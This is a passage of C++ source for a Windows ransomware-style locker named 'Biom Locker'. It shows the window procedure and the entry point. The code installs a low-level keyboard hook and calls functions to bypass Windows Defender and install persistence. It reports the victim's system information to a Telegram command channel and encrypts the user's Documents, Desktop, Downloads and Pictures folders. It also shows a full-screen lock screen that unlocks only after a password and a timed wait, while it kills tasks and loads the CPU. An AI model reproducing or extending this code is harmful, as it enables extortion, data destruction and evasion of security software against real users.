        else if (x >= cx - 150 && x <= cx + 150 && y >= cy + 80 && y <= cy + 120) { g_active_field = 2; InvalidateRect(h, nullptr, TRUE); }
        
        return 0;
    }
    case WM_CHAR: {
        if (g_unlocked || g_stage != 2) return 0;
        wchar_t ch = (wchar_t)wParam;
        
        std::string* current_input = nullptr;
        if (g_active_field == 0) current_input = &g_input_admin;
        else if (g_active_field == 1) current_input = &g_input_tester;
        else current_input = &g_input_user;

        if (ch == VK_BACK) { if (!current_input->empty()) current_input->pop_back(); }
        else if (ch == VK_RETURN) {
            std::string pass = *current_input;
            current_input->clear();
            
            if (pass == ADMIN_PASSWORD || pass == TESTER_PASSWORD || pass == USER_PASSWORD) {
                g_decrypting = true; g_decrypt_progress = 0;
                int wait_time = 0;
                if (pass == ADMIN_PASSWORD) wait_time = 30;
                else if (pass == TESTER_PASSWORD) wait_time = 900;
                else wait_time = 10800;

                std::thread([wait_time]{
                    std::this_thread::sleep_for(std::chrono::seconds(wait_time));
                    DecryptAllRoots(); RemovePersistence(); StopMusic();
                    HWND hBios = FindWindowW(BIOS_FAKE_CLASS, nullptr); if (hBios) DestroyWindow(hBios);
                    g_unlocked = true; g_running = false; g_rce_active = false;
                    PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                }).detach();
            } else { MessageBeep(MB_ICONERROR); }
        } else if (ch >= 32 && ch < 127 && current_input->size() < 16) { current_input->push_back((char)ch); }
        
        InvalidateRect(h, nullptr, TRUE); return 0;
    }
    case WM_TIMER: {
        g_timer_ticks++; 
        if (g_stage == 0 && g_timer_ticks > 20) { 
            g_stage = 1; 
            SpawnChaosWindows(); SpawnStorm(); ShowWatcherWindow(); StartGlitch(); 
            AudioBrightnessLock(); 
            PlaySoundW(L"SystemHand", NULL, SND_ALIAS | SND_ASYNC | SND_LOOP); 
            CloseAllApps(); 
            CreateThread(NULL, 0, TaskKiller, NULL, 0, NULL); 
        } 
        else if (g_stage == 1 && g_timer_ticks > 50) { 
            g_stage = 2; g_timer_ticks = 0; StartCpuLoad(); 
            std::thread(Watchdog).detach();
        }
        
        if (g_decrypting && !g_unlocked) { g_decrypt_progress += 2; if (g_decrypt_progress > 100) g_decrypt_progress = 100; }
        
        if (g_stage >= 1) {
            for (auto& drop : g_matrix) {
                drop.y += 5;
                if (drop.y > 600) { drop.y = 0; drop.x = rand() % 800; }
            }
        }
        InvalidateRect(h, nullptr, FALSE); return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(5, 5, 5)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetBkMode(dc, TRANSPARENT);

        if (g_stage >= 1) {
            SetTextColor(dc, RGB(0, 100, 0));
            HFONT f_mat = CreateFontW(14, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old_mat = (HFONT)SelectObject(dc, f_mat);
            for (auto& drop : g_matrix) { TextOutA(dc, drop.x, drop.y, drop.text.c_str(), (int)drop.text.length()); }
            SelectObject(dc, old_mat); DeleteObject(f_mat);
        }

        if (g_stage == 2) {
            if (!g_unlocked) {
                if (g_decrypting) {
                    SetTextColor(dc, RGB(255, 50, 50));
                    HFONT f = CreateFontW(36, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                    HFONT old = (HFONT)SelectObject(dc, f);
                    RECT r2 = r; r2.top = r.bottom / 2 - 80;
                    DrawTextW(dc, L"[!] DECRYPTING SYSTEM...", -1, &r2, DT_CENTER | DT_SINGLELINE);
                    SelectObject(dc, old); DeleteObject(f);
                    
                    RECT bar = { r.right / 2 - 200, r.bottom / 2, r.right / 2 + 200, r.bottom / 2 + 30 };
                    HBRUSH bg_bar = CreateSolidBrush(RGB(20, 20, 20)); FillRect(dc, &bar, bg_bar); DeleteObject(bg_bar);
                    RECT fill = { bar.left, bar.top, bar.left + (400 * g_decrypt_progress / 100), bar.bottom };
                    HBRUSH fg = CreateSolidBrush(RGB(0, 255, 0)); FillRect(dc, &fill, fg); DeleteObject(fg);
                    
                    wchar_t prog[32]; swprintf(prog, 32, L"%d%% COMPLETE", g_decrypt_progress);
                    SetTextColor(dc, RGB(0, 255, 0));
                    f = CreateFontW(20, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                    old = (HFONT)SelectObject(dc, f);
                    DrawTextW(dc, prog, -1, &bar, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                    SelectObject(dc, old); DeleteObject(f);
                } else {
                    SetTextColor(dc, RGB(255, 0, 0));
                    HFONT f1 = CreateFontW(56, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                    HFONT old = (HFONT)SelectObject(dc, f1);
                    RECT rt = r; rt.top = 60;
                    DrawTextW(dc, L"BIOM LOCKER", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP);
                    SelectObject(dc, old); DeleteObject(f1);
                    
                    int cx = r.right / 2, cy = r.bottom / 2;

                    SetTextColor(dc, RGB(0, 255, 0));
                    HFONT f_lbl = CreateFontW(16, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                    old = (HFONT)SelectObject(dc, f_lbl);
                    
                    RECT ra = { cx - 150, cy - 150, cx + 150, cy - 130 };
                    DrawTextW(dc, L"ADMIN KEY (WAIT 30s):", -1, &ra, DT_CENTER | DT_SINGLELINE);
                    RECT boxA = { cx - 150, cy - 120, cx + 150, cy - 80 };
                    HBRUSH bg = CreateSolidBrush(RGB(10, 10, 10)); HBRUSH oldb = (HBRUSH)SelectObject(dc, bg);
                    HPEN pen = CreatePen(PS_SOLID, 2, g_active_field == 0 ? RGB(0, 255, 0) : RGB(100, 0, 0)); HPEN oldp = (HPEN)SelectObject(dc, pen);
                    Rectangle(dc, boxA.left, boxA.top, boxA.right, boxA.bottom);
                    SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg); DeleteObject(pen);
                    SetTextColor(dc, RGB(255, 255, 255));
                    std::wstring maskedA(g_input_admin.size(), L'*');
                    DrawTextW(dc, maskedA.c_str(), -1, &boxA, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

                    SetTextColor(dc, RGB(255, 200, 0));
                    RECT rtt = { cx - 150, cy - 50, cx + 150, cy - 30 };
                    DrawTextW(dc, L"TESTER KEY (WAIT 15 MIN):", -1, &rtt, DT_CENTER | DT_SINGLELINE);
                    RECT boxT = { cx - 150, cy - 20, cx + 150, cy + 20 };
                    bg = CreateSolidBrush(RGB(10, 10, 10)); oldb = (HBRUSH)SelectObject(dc, bg);
                    pen = CreatePen(PS_SOLID, 2, g_active_field == 1 ? RGB(255, 200, 0) : RGB(100, 100, 0)); oldp = (HPEN)SelectObject(dc, pen);
                    Rectangle(dc, boxT.left, boxT.top, boxT.right, boxT.bottom);
                    SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg); DeleteObject(pen);
                    SetTextColor(dc, RGB(255, 255, 255));
                    std::wstring maskedT(g_input_tester.size(), L'*');
                    DrawTextW(dc, maskedT.c_str(), -1, &boxT, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

                    SetTextColor(dc, RGB(255, 50, 50));
                    RECT rtu = { cx - 150, cy + 50, cx + 150, cy + 70 };
                    DrawTextW(dc, L"USER KEY (WAIT 3 HOURS):", -1, &rtu, DT_CENTER | DT_SINGLELINE);
                    RECT boxU = { cx - 150, cy + 80, cx + 150, cy + 120 };
                    bg = CreateSolidBrush(RGB(10, 10, 10)); oldb = (HBRUSH)SelectObject(dc, bg);
                    pen = CreatePen(PS_SOLID, 2, g_active_field == 2 ? RGB(255, 50, 50) : RGB(100, 0, 0)); oldp = (HPEN)SelectObject(dc, pen);
                    Rectangle(dc, boxU.left, boxU.top, boxU.right, boxU.bottom);
                    SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg); DeleteObject(pen);
                    SetTextColor(dc, RGB(255, 255, 255));
                    std::wstring maskedU(g_input_user.size(), L'*');
                    DrawTextW(dc, maskedU.c_str(), -1, &boxU, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

                    SelectObject(dc, old); DeleteObject(f_lbl);
                }
            } else {
                SetTextColor(dc, RGB(0, 255, 0));
                HFONT f3 = CreateFontW(40, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
                HFONT old = (HFONT)SelectObject(dc, f3);
                RECT r3 = r; r3.top = r.bottom / 2;
                DrawTextW(dc, L"DECRYPTION SUCCESSFUL", -1, &r3, DT_CENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f3);
                std::thread([]{
                    std::this_thread::sleep_for(std::chrono::seconds(2));
                    PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                }).detach();
            }
        } else {
            SetTextColor(dc, RGB(0, 255, 0));
            HFONT f = CreateFontW(24, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old = (HFONT)SelectObject(dc, f);
            DrawTextW(dc, L"INITIALIZING...", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f);
        }
        EndPaint(h, &ps); return 0;
    }
    case WM_CLOSE: { if (g_unlocked) DestroyWindow(h); return 0; }
    case WM_DESTROY: PostQuitMessage(0); return 0;
    }
    return DefWindowProcW(h, m, wParam, lParam);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"BiomMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    srand((unsigned int)time(NULL));

    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardHookProc, GetModuleHandle(nullptr), 0);

    BypassDefender(); 
    InstallPersistence();
    CollectSystemInfo();
    
    JiggleMouse();
    std::thread(TelegramLoop).detach();
    SendTelegramMessage(GetSystemInfoString() + L"\nФайлы зашифрованы. Жду команды...", true);

    std::thread([]{
        wchar_t profile[MAX_PATH];
        if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
            for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
                fs::path p = std::wstring(profile) + sub;
                std::error_code ec;
                if (fs::exists(p, ec)) EncryptDirectory(p);
            }
        }
    }).detach();

    WNDCLASSW wc = {0}; wc.lpfnWndProc = WndProc; wc.hInstance = hInst; wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = MAIN_CLASS; RegisterClassW(&wc);
    
    int screenW = GetSystemMetrics(SM_CXSCREEN), screenH = GetSystemMetrics(SM_CYSCREEN);
    g_hwnd = CreateWindowExW(WS_EX_TOPMOST, MAIN_CLASS, L"Biom Locker", WS_OVERLAPPEDWINDOW | WS_VISIBLE, 0, 0, screenW, screenH, nullptr, nullptr, hInst, nullptr);
    SetTimer(g_hwnd, 1, 100, nullptr);

    MSG msg;
    while (GetMessage(&msg, nullptr, 0, 0)) { TranslateMessage(&msg); DispatchMessage(&msg); }
    UnhookWindowsHookEx(g_hook);
    return 0;
}
